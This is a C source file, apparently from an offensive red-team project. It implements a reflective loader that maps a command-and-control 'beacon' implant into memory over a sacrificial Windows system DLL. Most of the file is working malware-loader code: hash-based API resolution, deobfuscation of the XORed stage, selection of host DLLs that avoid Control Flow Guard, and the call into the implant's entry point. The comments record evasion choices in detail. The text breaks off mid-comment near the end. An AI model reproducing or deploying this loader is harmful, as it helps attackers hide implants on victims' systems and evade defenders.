/* Image-backed reflective loader (UDRL, AceLdr lineage) - x64 and x86.
 *
 * Contract (reverse-engineered from 4.9.1, docs/EVASION-ROADMAP.md section 14):
 *   - compiled to a COFF object; the team server's loader extraction takes
 *     the LAST executable section's raw bytes (OBJParser.hasSection(".text")
 *     else the last IMAGE_SCN_MEM_EXECUTE section) and BeaconRDLL.process
 *     writes them at the beacon DLL's ReflectiveLoader export (the INT3 wall:
 *     5KB on the stock slots, 50KB on the x64 rl0k build). The DOS header is
 *     then patched to jump to that export. Therefore byte 0 of the extracted
 *     section IS the runtime entry - it MUST be ReflectiveLoader, not a
 *     static helper. Helpers are __forceinline; the ones the compiler keeps
 *     outlined land in .text$mn, which comes before the export's COMDAT
 *     (.text$aaa) in the section table, so the export is the section taken.
 *     udrl/check_object.py asserts every point of this on the built object.
 *   - at runtime the artifact container holds the patched DLL as a FLAT FILE
 *     copy in memory and calls this export (the DOS header stub jumps to it;
 *     nothing is passed in). The loader finds its own image by walking down
 *     from its own address for the header whose export table points back at
 *     it (bw_is_home) - the copy may sit anywhere inside the container's
 *     buffer (a stager's starts 0x18 bytes in, behind the XOR decoder) -,
 *     maps the beacon image into a
 *     sacrificial module, calls DllMain(base, DLL_METASPLOIT_ATTACH(4),
 *     lpParameter) and NEVER returns (our DllMain starts the beacon loop on
 *     reason 4, not PROCESS_ATTACH).
 *
 * COFF self-containment (OBJExecutableSimple rejects anything else):
 *   - NO string literals (.rdata relocs) - wide names are stack QWORDs, API
 *     names are found by ROR13 hash
 *   - NO CRT - __stosb/__movsb, never memset/memcpy-shaped loops
 *   - NO direct Win32 calls - everything resolved by hash from kernel32
 *   - NO data relocations: the extractor only fixes REL32 references whose
 *     target is in the taken section. x64 takes its own address with
 *     lea [rip+disp32]. x86 has no rip-relative addressing and &function is
 *     an absolute DIR32NB reference, so there the entry re-enters itself
 *     through a real rel32 call and reads the return address (BW_REENTRY).
 *
 * Image-backed mapping (AceLdr lineage), not unbacked RWX:
 *   1. PEB-walk kernel32; hash-resolve the APIs
 *   2. LoadLibraryExW a sacrificial system DLL (DONT_RESOLVE_DLL_REFERENCES)
 *   3. RW the sacrificial .text, copy the beacon at natural RVAs, undo
 *      .stage.obfuscate (bw_unxor*) if the team server applied it
 *   4. reloc + IAT, restore per-section protections
 *   5. DllMain(sc_base, 4, lpParameter) - never returns
 */

#include <windows.h>
#include <intrin.h>

/* the stack QWORDs the names are built with (windows.h's own QWORD is not
 * in scope in this translation unit) */
typedef unsigned long long BW_QWORD;
#define QWORD BW_QWORD

#if defined(_M_X64)
typedef unsigned long long BW_PTR;                  /* pointer-sized unsigned */
#define BW_HOSTS            3
#define BW_PEB()            ((BW_PTR)__readgsqword(0x60))
#define BW_PEB_LDR          0x18                    /* PEB->Ldr */
#define BW_LDR_INLOAD       0x10                    /* Ldr->InLoadOrderModuleList */
#define BW_LDR_DLLBASE      0x30                    /* entry->DllBase */
#define BW_LDR_BASENAME     0x60                    /* entry->BaseDllName.Buffer */
#define BW_REL_BASED        10                      /* IMAGE_REL_BASED_DIR64 */
#define BW_ORD_FLAG         0x8000000000000000ULL
#define BW_MACHINE          IMAGE_FILE_MACHINE_AMD64
#define BW_OPT_MAGIC        IMAGE_NT_OPTIONAL_HDR64_MAGIC
#elif defined(_M_IX86)
typedef unsigned long BW_PTR;
#define BW_HOSTS            5
#define BW_PEB()            ((BW_PTR)__readfsdword(0x30))
#define BW_PEB_LDR          0x0C
#define BW_LDR_INLOAD       0x0C
#define BW_LDR_DLLBASE      0x18
#define BW_LDR_BASENAME     0x30
#define BW_REL_BASED        3                       /* IMAGE_REL_BASED_HIGHLOW */
#define BW_ORD_FLAG         0x80000000UL
#define BW_REENTRY          0xB7E2D0A5UL
#define BW_MACHINE          IMAGE_FILE_MACHINE_I386
#define BW_OPT_MAGIC        IMAGE_NT_OPTIONAL_HDR32_MAGIC
#else
#error "udrl/ReflectiveLoader.c builds for x64 or x86 only"
#endif

#define BW_H_LOADLIBRARYA  0xEC0E4E8EUL
#define BW_H_GETPROCADDR   0x7C0DFCAAUL
#define BW_H_VIRTUALPROT   0x7946C61BUL
#define BW_H_VIRTUALQUERY  0xA3C8C8AAUL
#define BW_H_LOADLIBEXW    0x0753A512UL
#define BW_H_FREELIBRARY   0x4DC9D5A0UL
#define BW_H_EXITTHREAD    0x60E0CEEFUL
#define BW_H_FLUSHICACHE   0x53120980UL
#define BW_H_GETCURPROC    0x7B8F17E6UL
/* C-56: Sleep for stage drip-loading (rdll_use_driploading) */
#define BW_H_SLEEP         0xDB2D49B0UL
/* raw-first step 3: the bytes from the export entry that are this function
 * and stay plain when the team server obfuscates the stage (pe.StageObfuscate
 * takes the same number from BeaconRDLL.LOADER_MAX, which is also the most
 * it pastes). 8000 rather than 8192: the sleeves' 8K wall comes out a few
 * bytes shorter, the compiler folds some of it, and this must not reach
 * past it into the stub's tail. */
#define BW_LOADER_BYTES    8000
/* how many of the best-fitting host candidates the seed picks among */
#define BW_FIT             3
/* load config GuardFlags of a host that is instrumented for Control Flow
 * Guard or carries a table of valid call targets (the SDK's
 * IMAGE_GUARD_CF_INSTRUMENTED | IMAGE_GUARD_CF_FUNCTION_TABLE_PRESENT) */
#define BW_GUARD_CF        0x500

typedef HMODULE (WINAPI *BW_LOADLIBA)(LPCSTR);
typedef FARPROC (WINAPI *BW_GETPROC)(HMODULE, LPCSTR);
typedef BOOL    (WINAPI *BW_VPROT)(LPVOID, SIZE_T, DWORD, PDWORD);
typedef SIZE_T  (WINAPI *BW_VQUERY)(LPCVOID, PMEMORY_BASIC_INFORMATION, SIZE_T);
typedef HMODULE (WINAPI *BW_LOADLIBEXW)(LPCWSTR, HANDLE, DWORD);
typedef BOOL    (WINAPI *BW_FREELIB)(HMODULE);
typedef VOID    (WINAPI *BW_EXITTHR)(DWORD);
typedef VOID    (WINAPI *BW_SLEEP)(DWORD);
typedef BOOL    (WINAPI *BW_FLUSH)(HANDLE, LPCVOID, SIZE_T);
typedef HANDLE  (WINAPI *BW_GETCUR)(void);
typedef BOOL    (WINAPI *BW_DLLMAIN)(void *, DWORD, void *);

static __forceinline void * bw_zero(void * dst, SIZE_T n) {
    __stosb((unsigned char *)dst, 0, n);
    return dst;
}

static __forceinline void * bw_copy(void * dst, const void * src, SIZE_T n) {
    __movsb((unsigned char *)dst, (const unsigned char *)src, n);
    return dst;
}

static __forceinline int bw_wieq(const unsigned short * a, const unsigned short * b) {
    while (*a && *b) {
        unsigned short ca = *a, cb = *b;
        if (ca >= 'A' && ca <= 'Z') ca += 0x20;
        if (cb >= 'A' && cb <= 'Z') cb += 0x20;
        if (ca != cb) return 0;
        a++; b++;
    }
    return *a == *b;
}

#if defined(_MSC_VER) && !defined(__clang__)
/* MSVC's auto-vectorizer versions a loop with a runtime check of the CRT's
 * __isa_available when the vector form wants more than SSE2. That is an
 * external symbol: the bake carries this section only, so the team server
 * rejects the object (the 2026-11-22 MSVC build had exactly this reloc in
 * the drip-marker scan and only the clang build of that day stayed usable).
 * No loop in this file needs a vector form - they all run once, at boot. */
#define BW_NO_VECTOR __pragma(loop(no_vector))
#else
#define BW_NO_VECTOR
#endif

/* .stage.obfuscate (raw-first step 3, 2026-12-06). pe.StageObfuscate on the
 * team server XORs the image's executable sections, its section names and
 * every name in its import and export directories with a 4-byte key that it
 * parks in NumberOfSymbols - which is 0 when the option is off, so that one
 * field says whether there is anything to undo. Nothing else in the image is
 * touched, and neither are the BW_LOADER_BYTES from the export entry: that
 * is this function, running from the plain file copy.
 *
 * The work is done on the mapped copy, after the sections are in place and
 * before the relocations and the imports are processed, so everything
 * downstream sees the image as it was built. A byte at offset i of a code
 * section goes with key[i & 3]; a name's with key[i & 3], i from the name's
 * first byte. Zeros stay zero (the key is picked so that no other byte
 * becomes one), which is how a name ends.
 *
 * n bytes from p, the key byte of the first being key[ph & 3] */
static __forceinline void bw_unxor(unsigned char * p, SIZE_T n, const unsigned char * key, SIZE_T ph) {
    BW_NO_VECTOR
    while (n-- != 0) {
        *p = (unsigned char)(*p ^ key[ph & 3]);
        p++;
        ph++;
    }
}

/* a NUL-terminated name, in place */
static __forceinline void bw_unxor_name(unsigned char * p, const unsigned char * key) {
    unsigned int i = 0;
    BW_NO_VECTOR
    while (p[i] != 0) {
        p[i] = (unsigned char)(p[i] ^ key[i & 3]);
        i++;
    }
}

/* Is c the DOS header of the image we are running from? (c + 0x3C has
 * already been read by the caller: a sane e_lfanew.)
 *
 * It does NOT look for MZ / PE\0\0: the profile may replace both (the stock
 * Fortra loader carried those two magics as compares and the team server
 * patched them per export - BeaconRDLL.fixLoaderMZ / fixLoaderPE); the
 * fields around them are what a profile cannot change. A candidate passes
 * when it parses as an image of our architecture whose export table puts a
 * function exactly where we sit (the loader IS the export, so that ties the
 * header to US: an image embedded in the beacon's own data cannot pass by
 * accident). x86's pc is a return address a few bytes into the function,
 * hence the 0x200 slack instead of an exact match.
 *
 * The templates are built with FileAlignment 0x200 and SectionAlignment
 * 0x1000, so a raw offset is NOT the RVA (.text: RVA 0x1000, raw 0x400; the
 * x64 export: RVA 0x23df0, raw 0x231f0): both sides are taken to RVAs
 * through the section table.
 *
 * [c, high) is memory the caller knows to be committed and readable; every
 * read made here is checked against high first, so a false candidate can
 * only read what is there to be read.
 *
 * *home gets the RVA of the export we are: the function the export table
 * puts where we sit. .stage.obfuscate leaves that many bytes plain and this
 * is where they are in the mapped image. */
static __forceinline int bw_is_home(unsigned char * c, BW_PTR pc, unsigned char * high, DWORD * home) {
    DWORD mine, rva, nfuncs, i, exp_rva, nsec, of, fo;
    IMAGE_NT_HEADERS * nth;
    IMAGE_SECTION_HEADER * sec;
    IMAGE_EXPORT_DIRECTORY * ed;
    DWORD * funcs;

    nth = (IMAGE_NT_HEADERS *)(c + *(DWORD *)(c + 0x3C));
    if ((unsigned char *)nth + 0x100 > high)
        return 0;
    if (nth->FileHeader.Machine != BW_MACHINE
        || nth->FileHeader.SizeOfOptionalHeader != sizeof(IMAGE_OPTIONAL_HEADER)
        || nth->OptionalHeader.Magic != BW_OPT_MAGIC)
        return 0;
    nsec = nth->FileHeader.NumberOfSections;
    if (nsec == 0 || nsec > 96)
        return 0;
    sec = IMAGE_FIRST_SECTION(nth);
    if ((unsigned char *)sec + sizeof(IMAGE_SECTION_HEADER) * nsec > high)
        return 0;
    exp_rva = nth->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    mine = (DWORD)(pc - (BW_PTR)c);

    /* one pass over the section table: the export directory's place in the
     * file copy, and the RVA of the place we sit */
    of = 0xFFFFFFFF;
    rva = 0xFFFFFFFF;
    for (i = 0; i < nsec; i++) {
        DWORD va = sec[i].VirtualAddress;
        DWORD vs = sec[i].Misc.VirtualSize;
        DWORD rs = sec[i].SizeOfRawData;
        DWORD ptr = sec[i].PointerToRawData;
        if (exp_rva >= va && exp_rva - va < (vs ? vs : rs))
            of = exp_rva - va + ptr;
        if (mine >= ptr && mine - ptr < rs)
            rva = va + (mine - ptr);
    }
    if (of == 0xFFFFFFFF || c + of + 0x28 > high)
        return 0;
    ed = (IMAGE_EXPORT_DIRECTORY *)(c + of);
    nfuncs = ed->NumberOfFunctions;
    if (nfuncs == 0 || nfuncs > 4096)
        return 0;

    /* and the place of its function array */
    exp_rva = ed->AddressOfFunctions;
    fo = 0xFFFFFFFF;
    for (i = 0; i < nsec; i++) {
        DWORD va = sec[i].VirtualAddress;
        DWORD vs = sec[i].Misc.VirtualSize;
        DWORD rs = sec[i].SizeOfRawData;
        DWORD ptr = sec[i].PointerToRawData;
        if (exp_rva >= va && exp_rva - va < (vs ? vs : rs))
            fo = exp_rva - va + ptr;
    }
    if (fo == 0xFFFFFFFF || c + fo + 4 * nfuncs > high)
        return 0;
    funcs = (DWORD *)(c + fo);
    if (rva == 0xFFFFFFFF)
        return 0;
    for (i = 0; i < nfuncs; i++) {
        DWORD f = funcs[i];
        if (f <= rva && rva - f < 0x200) {
#if defined(_M_X64)
            *home = rva;            /* our own address, exact */
#else
            *home = f;              /* pc is a return address inside the function */
#endif
            return 1;
        }
    }
    return 0;
}

static __forceinline unsigned long bw_hash(const char * s) {
    unsigned long h = 0;
    while (*s) {
        h = (h >> 13) | (h << 19);
        h += (unsigned char)*s++;
    }
    return h;
}

static __forceinline void * bw_peb_ldr_list(void) {
    BW_PTR peb = BW_PEB();
    BW_PTR ldr = *(BW_PTR *)(peb + BW_PEB_LDR);
    return (void *)(ldr + BW_LDR_INLOAD);
}

static __forceinline void * bw_find_module(const unsigned short * want) {
    void * head = bw_peb_ldr_list();
    void * cur = *(void **)head;
    while (cur != head) {
        void * base = *(void **)((unsigned char *)cur + BW_LDR_DLLBASE);
        unsigned short * name = *(unsigned short **)((unsigned char *)cur + BW_LDR_BASENAME);
        if (base != NULL && name != NULL && bw_wieq(name, want))
            return base;
        cur = *(void **)cur;
    }
    return 0;
}

/* The host candidates' SizeOfImage as measured on Windows 10 19044,
   smallest first (the same table as check_object.py's HOSTS; the names
   are in the entry's loop). */
static __forceinline DWORD bw_host_size(int k) {
#if defined(_M_X64)
    if (k == 0) return 0x0CE000;      /* UIRibbonRes.dll */
    if (k == 1) return 0x11C000;      /* shellstyle.dll */
    return 0x598000;                  /* spwizimg.dll */
#else
    if (k == 0) return 0x083000;      /* msjetoledb40.dll */
    if (k == 1) return 0x08B000;      /* ir50_qcoriginal.dll */
    if (k == 2) return 0x09E000;      /* msrepl40.dll */
    if (k == 3) return 0x0A1000;      /* mswstr10.dll */
    return 0x11C000;                  /* shellstyle.dll */
#endif
}

/* Is a mapped host really instrumented for Control Flow Guard?
 *
 * The header bit (IMAGE_DLLCHARACTERISTICS_GUARD_CF, 0x4000) does not say.
 * Windows Server 2022 sets it on all three x64 candidates and none of them
 * is instrumented - they have no load config directory at all. Taken for
 * the answer until 2026-12-19, it left the x64 beacon with no host there:
 * every candidate was skipped and the loader returned 0.
 *
 * What counts is the load config directory's GuardFlags. Over an image that
 * is not instrumented every address stays a valid call target and the
 * beacon runs as over any other module, in a CFG process too. Over one that
 * is, only its own function table is valid: the beacon runs until system
 * code first enters it through a guarded indirect call - a thread started
 * in it ends the process with 0xC0000409 (measured 2026-12-19: Windows 10's
 * xpsservices.dll and six instrumented DLLs of Server 2022 do, whether the
 * loader mapped them or NtMapViewOfSection did; spwizimg.dll of Server 2022
 * and the .NET native image mscorlib.ni.dll do not).
 *
 * GuardFlags is at +0x90 of IMAGE_LOAD_CONFIG_DIRECTORY64 and at +0x58 of
 * IMAGE_LOAD_CONFIG_DIRECTORY32 (8-byte fields, 4-byte aligned there), and
 * the directory starts with its own size. No directory, or one that ends
 * before GuardFlags: an image that is not instrumented. One that says it
 * is: not a host. */
static __forceinline int bw_host_instrumented(unsigned char * cand, IMAGE_NT_HEADERS * nth, DWORD soi) {
    const IMAGE_DATA_DIRECTORY d = nth->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG];
    const unsigned char * lc = cand + d.VirtualAddress;
    DWORD off = (BW_OPT_MAGIC == IMAGE_NT_OPTIONAL_HDR64_MAGIC) ? 0x90 : 0x58;
    if (d.VirtualAddress == 0 || d.VirtualAddress > soi || d.Size > soi - d.VirtualAddress)
        return 0;
    if (d.Size < off + 4 || *(DWORD *)lc < off + 4)
        return 0;
    return (*(DWORD *)(lc + off) & BW_GUARD_CF) != 0;
}

/* IMAGE_EXPORT_DIRECTORY:
 *   +0x14 NumberOfFunctions
 *   +0x18 NumberOfNames
 *   +0x1C AddressOfFunctions   <- the RVA array, NOT +0x14
 *   +0x20 AddressOfNames
 *   +0x24 AddressOfNameOrdinals
 * A first-cut bug treated +0x14 as AddressOfFunctions, so every "resolved"
 * API was kernel32+NumberOfFunctions (the DOS stub). */
static __forceinline void * bw_find_export_hash(void * base, unsigned long want) {
    unsigned char * b = (unsigned char *)base;
    IMAGE_NT_HEADERS * nth = (IMAGE_NT_HEADERS *)(b + *(DWORD *)(b + 0x3C));
    DWORD exp_rva = nth->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    DWORD exp_sz = nth->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].Size;
    IMAGE_EXPORT_DIRECTORY * ed;
    DWORD * names;
    WORD * ords;
    DWORD * funcs;
    DWORD nnames, i;

    if (exp_rva == 0)
        return NULL;
    ed = (IMAGE_EXPORT_DIRECTORY *)(b + exp_rva);
    nnames = ed->NumberOfNames;
    funcs = (DWORD *)(b + ed->AddressOfFunctions);
    names = (DWORD *)(b + ed->AddressOfNames);
    ords  = (WORD  *)(b + ed->AddressOfNameOrdinals);
    for (i = 0; i < nnames; i++) {
        char * nm = (char *)(b + names[i]);
        if (bw_hash(nm) == want) {
            DWORD frva = funcs[ords[i]];
            /* forwarder: RVA falls inside the export directory */
            if (frva >= exp_rva && frva < exp_rva + exp_sz)
                return NULL;
            return b + frva;
        }
    }
    return NULL;
}

static __forceinline int bw_process_reloc(unsigned char * image, DWORD size_of_image) {
    IMAGE_NT_HEADERS * nth = (IMAGE_NT_HEADERS *)(image + *(DWORD *)(image + 0x3C));
    IMAGE_DATA_DIRECTORY rel = nth->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    IMAGE_BASE_RELOCATION * block;
    IMAGE_BASE_RELOCATION * end;
    DWORD_PTR delta;
    DWORD i;

    if (rel.VirtualAddress == 0 || rel.Size == 0)
        return 1;
    if ((DWORD_PTR)nth->OptionalHeader.ImageBase == (DWORD_PTR)image)
        return 1;

    delta = (DWORD_PTR)image - nth->OptionalHeader.ImageBase;
    block = (IMAGE_BASE_RELOCATION *)(image + rel.VirtualAddress);
    end = (IMAGE_BASE_RELOCATION *)((unsigned char *)block + rel.Size);

    while (block < end && block->SizeOfBlock > 0) {
        WORD * entries = (WORD *)((unsigned char *)block + sizeof(IMAGE_BASE_RELOCATION));
        DWORD count = (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        DWORD page = block->VirtualAddress;
        for (i = 0; i < count; i++) {
            if ((entries[i] >> 12) == BW_REL_BASED) {
                DWORD_PTR * p = (DWORD_PTR *)(image + page + (entries[i] & 0xFFF));
                if ((BW_PTR)p < (BW_PTR)image + size_of_image)
                    *p = (DWORD_PTR)((BW_PTR)*p + delta);
            }
        }
        block = (IMAGE_BASE_RELOCATION *)((unsigned char *)block + block->SizeOfBlock);
    }
    return 1;
}

/* xkey is the .stage.obfuscate key (NULL when the stage was not obfuscated):
 * the DLL names and the function names are XORed in the image until they
 * are undone here, each the moment before it is used. They stay plain: a
 * loaded image with an import directory of gibberish is its own oddity. */
static __forceinline int bw_fill_iat(unsigned char * image, BW_LOADLIBA pLoadLibraryA, BW_GETPROC pGetProcAddress, const unsigned char * xkey) {
    IMAGE_NT_HEADERS * nth = (IMAGE_NT_HEADERS *)(image + *(DWORD *)(image + 0x3C));
    IMAGE_DATA_DIRECTORY imp = nth->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    IMAGE_IMPORT_DESCRIPTOR * desc;
    IMAGE_IMPORT_DESCRIPTOR * desc_end;

    if (imp.VirtualAddress == 0)
        return 1;
    desc = (IMAGE_IMPORT_DESCRIPTOR *)(image + imp.VirtualAddress);
    desc_end = (IMAGE_IMPORT_DESCRIPTOR *)((unsigned char *)desc + imp.Size);

    for (; desc < desc_end && desc->Name != 0; desc++) {
        unsigned char * dllname = image + desc->Name;
        HMODULE hmod;
        BW_PTR * lookup;
        BW_PTR * thunk;

        if (xkey != NULL)
            bw_unxor_name(dllname, xkey);
        hmod = pLoadLibraryA((LPCSTR)dllname);
        if (hmod == NULL)
            return 0;
        lookup = (BW_PTR *)(image + (desc->OriginalFirstThunk ? desc->OriginalFirstThunk : desc->FirstThunk));
        thunk  = (BW_PTR *)(image + desc->FirstThunk);
        for (; *lookup; lookup++, thunk++) {
            BW_PTR v = *lookup;
            FARPROC fn;
            if (v & BW_ORD_FLAG)
                fn = pGetProcAddress(hmod, (LPCSTR)(v & 0xFFFF));
            else {
                unsigned char * fname = image + v + 2;
                if (xkey != NULL)
                    bw_unxor_name(fname, xkey);
                fn = pGetProcAddress(hmod, (LPCSTR)fname);
            }
            if (fn == NULL)
                return 0;
            *thunk = (BW_PTR)(DWORD_PTR)fn;
        }
    }
    return 1;
}

/* Force this body into .text$aaa so it is the last executable section the
 * team server's extractor picks (the helpers that stay outlined are in
 * .text$mn, emitted before the COMDAT). */
#pragma code_seg(".text$aaa")

__declspec(dllexport) ULONG_PTR WINAPI ReflectiveLoader(LPVOID lpParameter)
{
    unsigned char * flat;
    BW_PTR kern;
    BW_LOADLIBA    pLoadLibraryA;
    BW_GETPROC     pGetProcAddress;
    BW_VPROT       pVP;
    BW_VQUERY      pVQ;
    BW_LOADLIBEXW  pLLW;
    BW_FREELIB     pFL;
    BW_EXITTHR     pET;
    BW_FLUSH       pFlush;
    BW_GETCUR      pGetCur;
    BW_SLEEP       pSleep;
    IMAGE_NT_HEADERS * nth;
    IMAGE_SECTION_HEADER * sec;
    DWORD nsec, i;
    DWORD size_of_image;
    DWORD entry;
    DWORD entry_rva = 0;
    const unsigned char * xkey = NULL;
    unsigned char * sc_base = NULL;
    SIZE_T sc_span = 0;
    int k;
    BW_DLLMAIN dllmain;

#if defined(_M_IX86)
    /* x86: our own address without an absolute reference (header, "NO data
     * relocations"). A real call to ourselves puts an address inside this
     * function on the stack; the re-entered call reads it. The volatile
     * store AND load after the call keep the compiler from turning the
     * recursion into a tail jump, which would hand back the OUTER return
     * address instead. Nothing is passed in on either entry (the caller
     * decides nothing through the stack), so the magic only tells the two
     * entries apart. */
    if ((BW_PTR)lpParameter != BW_REENTRY) {
        volatile BW_PTR keep = 0;
        ULONG_PTR r = ReflectiveLoader((LPVOID)BW_REENTRY);
        keep = (BW_PTR)&keep;
        return r + (keep & 0);
    }
#endif

    /* Resolve kernel32 + VirtualQuery FIRST: the location block below
     * calls pVQ, and reading it before assignment reads an uninitialized
     * stack slot (1fe0665 booted-and-died exactly this way - the != NULL
     * guard is worthless against garbage). Nothing before the PE parse
     * needs `flat`, so the walk order is free to change. */
    {
        unsigned short kname[16];
        QWORD * kq = (QWORD *)kname;
        kq[0] = 0x006E00720065006BULL;
        kq[1] = 0x00320033006C0065ULL;
        kq[2] = 0x006C006C0064002EULL;
        kq[3] = 0x0000000000000000ULL;
        kern = (BW_PTR)bw_find_module(kname);
    }
    if (kern == 0)
        return 0;

    pVQ             = (BW_VQUERY)    bw_find_export_hash((void *)kern, BW_H_VIRTUALQUERY);
    if (pVQ == NULL)
        return 0;

    /* this function runs FROM the wall (.text) of a flat copy of the image.
     * Locate the image that owns us: walk DOWN from our own address, byte by
     * byte, and take the first header that claims us as an export
     * (bw_is_home). Never lower than the allocation we sit in, and never
     * more than 4MB.
     *
     * Why not the allocation's base: that was the whole story until the
     * first staged test (2026-12-06, run under cdb). A stager downloads the
     * stage into one VirtualAlloc buffer whose first bytes are the team
     * server's XOR decoder stub and key (ArtifactUtils.XorEncode: on x64
     * xor64.bin + a 4-byte key, 0x18 bytes - the DLL began at +0x18; the x86
     * prefix is another stub with 1..31 random bytes in it), and every
     * launcher is free to put the image wherever it likes inside its own
     * buffer. The allocation base handed back garbage: e_lfanew 0x8364ffff,
     * fault at once. The old fallback - MZ + PE\0\0 on 4K steps - could not
     * have helped either: a header 0x18 into a page is not on any step, the
     * probe read pages it had not vouched for, and a profile may replace
     * both magics.
     *
     * Two walks with VirtualQuery first, one region per step, measure the
     * run of committed, readable memory around our page: [low, high). The
     * scan stays inside it and bw_is_home compares every far read against
     * high - so no probe can fault, and no per-candidate syscall is needed
     * (the first version asked VirtualQuery nine times per candidate and
     * grew the object 1.5KB past the wall: run 47575200646). */
    {
        MEMORY_BASIC_INFORMATION mbi;
#if defined(_M_X64)
        BW_PTR pc = (BW_PTR)(DWORD_PTR)&ReflectiveLoader;
#else
        BW_PTR pc = (BW_PTR)_ReturnAddress();
#endif
        unsigned char * mine = (unsigned char *)(pc & ~(BW_PTR)0xFFF);
        unsigned char * floor = mine - 0x400000;
        unsigned char * low, * high, * p, * c;

        flat = NULL;
        if (pVQ((LPCVOID)mine, &mbi, sizeof(mbi)) != 0
            && mbi.AllocationBase != NULL
            && (unsigned char *)mbi.AllocationBase > floor)
            floor = (unsigned char *)mbi.AllocationBase;

        /* up: one region per query, as far as it is all readable, 64MB cap */
        high = mine + 0x1000;
        p = high;
        for (;;) {
            if (pVQ((LPCVOID)p, &mbi, sizeof(mbi)) == 0
                || mbi.State != MEM_COMMIT
                || (mbi.Protect & (PAGE_NOACCESS | PAGE_GUARD)) != 0)
                break;
            p = (unsigned char *)mbi.BaseAddress + mbi.RegionSize;
            if (p <= high || p > mine + 0x4000000)
                break;
            high = p;
        }
        /* down: the same, not past the floor */
        low = mine;
        for (;;) {
            if (low <= floor) {
                low = floor;
                break;
            }
            if (pVQ((LPCVOID)(low - 1), &mbi, sizeof(mbi)) == 0
                || mbi.State != MEM_COMMIT
                || (mbi.Protect & (PAGE_NOACCESS | PAGE_GUARD)) != 0)
                break;
            p = (unsigned char *)mbi.BaseAddress;
            if (p >= low)
                break;
            low = p < floor ? floor : p;
        }

        BW_NO_VECTOR
        for (c = (unsigned char *)pc; c > low && flat == NULL; ) {
            DWORD lf;
            c--;
            /* c + 0x40 is still below the end of our own page, inside [low, high) */
            lf = *(DWORD *)(c + 0x3C);
            if (lf >= 0x40 && lf < 0x10000 && bw_is_home(c, pc, high, &entry_rva))
                flat = c;
        }
        if (flat == NULL)
            return 0;
    }

    nth = (IMAGE_NT_HEADERS *)(flat + *(DWORD *)(flat + 0x3C));
    nsec = nth->FileHeader.NumberOfSections;
    sec = IMAGE_FIRST_SECTION(nth);
    size_of_image = nth->OptionalHeader.SizeOfImage;
    /* .stage.obfuscate: the key, as the 4 bytes it is in the file */
    if (nth->FileHeader.NumberOfSymbols != 0)
        xkey = (const unsigned char *)&nth->FileHeader.NumberOfSymbols;

    pLoadLibraryA   = (BW_LOADLIBA)  bw_find_export_hash((void *)kern, BW_H_LOADLIBRARYA);
    pGetProcAddress = (BW_GETPROC)   bw_find_export_hash((void *)kern, BW_H_GETPROCADDR);
    pVP             = (BW_VPROT)     bw_find_export_hash((void *)kern, BW_H_VIRTUALPROT);
    pLLW            = (BW_LOADLIBEXW)bw_find_export_hash((void *)kern, BW_H_LOADLIBEXW);
    pFL             = (BW_FREELIB)   bw_find_export_hash((void *)kern, BW_H_FREELIBRARY);
    pET             = (BW_EXITTHR)   bw_find_export_hash((void *)kern, BW_H_EXITTHREAD);
    pFlush          = (BW_FLUSH)     bw_find_export_hash((void *)kern, BW_H_FLUSHICACHE);
    pGetCur         = (BW_GETCUR)    bw_find_export_hash((void *)kern, BW_H_GETCURPROC);
    pSleep          = (BW_SLEEP)     bw_find_export_hash((void *)kern, BW_H_SLEEP);
    if (pLoadLibraryA == NULL || pGetProcAddress == NULL || pVP == NULL ||
        pLLW == NULL)
        return 0;

    /* Map at the sacrificial HMODULE, not at its .text. RtlPcToFileHeader /
     * PEB walks still report the real module base; if we handed DllMain a
     * .text pointer, every RVA the beacon applies is 0x1000 too high and
     * leftover original code (xpsservices EP at +0x1cf3e0, past our 0x67000
     * overlay) stays PAGE_READWRITE - BEX64 DEP at 0x1d29d8 on the last
     * dump. AceLdr copies the implant at the module base for this reason.
     *
     * Candidates must have SizeOfImage > beacon SizeOfImage. Control Flow
     * Guard instrumentation in the host is fatal: ntdll still holds the
     * sacrificial module's CFG bitmap, so the indirect call to our DllMain
     * is rejected and the dispatch lands in leftover original code (BEX64
     * at xpsservices+0x1cfa89 on the previous dump). What says
     * "instrumented" is the image's load config, not the header's
     * IMAGE_DLLCHARACTERISTICS_GUARD_CF = 0x4000 (bw_host_instrumented,
     * 2026-12-19). On Windows 10 19044 every candidate below has neither. A
     * module the host already has loaded is skipped: LoadLibraryExW would
     * hand back the live module and we would write the beacon over code in
     * use.
     *
     * Which one (raw-first step 3b, 2026-12-06). Until now the first one
     * that fitted was taken, and that was always the same: spwizimg.dll on
     * x64 (5.9MB for a 790KB image - 4.8MB of it left PAGE_NOACCESS behind
     * the beacon), shellstyle.dll on x86. Now the team server puts a seed
     * in PointerToSymbolTable for each payload (pe.BeaconRDLL), and the
     * one that fits best is not the only one that gets used: bw_host_size
     * is the candidates' SizeOfImage as measured on Windows 10 19044,
     * smallest first; the smallest one that can hold the image and the
     * BW_FIT - 1 behind it are the fit, and the seed picks where among
     * them the trying starts. What is left over behind the beacon is that
     * much smaller as well. (The sizes differ between Windows builds: the
     * checks are against whatever the target has, and a candidate that is
     * not there, is too small or is instrumented is skipped for the next.)
     * No seed (0) is the best fit.
     *
     * The list is per architecture (the same file has a different size in
     * System32 and SysWOW64). SizeOfImage in brackets is the one measured
     * on Windows 10 19044; the check is against whatever the target has,
     * and so is the loaded image's load config (bw_host_instrumented), in
     * case a later Windows build ships one of them instrumented.
     * Since the UDC2 scratch buffers left .data (beacon_udc2.cpp) the beacon
     * image is 0xC2000 (x64) / 0x7E000 (x86), the rl0k sleeve 0xD0000.
     *
     * What a DLL has to be to be in this list, all checked on the files of
     * Windows 10 19044 (_re/host_candidates.py): built for this architecture,
     * executable, every page of its image backed by a section, and not
     * instrumented for Control Flow Guard by its load config (396 x64 DLLs of
     * these sizes there are). A scan by that rule finds three more x64 ones on
     * that system (FXSRESM.dll, NL7Models0804.dll, adtschema.dll), left out
     * because the beacon was never run over them. Windows Server 2022 (20348) has
     * not one x64 DLL of these sizes in System32 without the header bit:
     * its three carry it and none is instrumented, and while the bit was
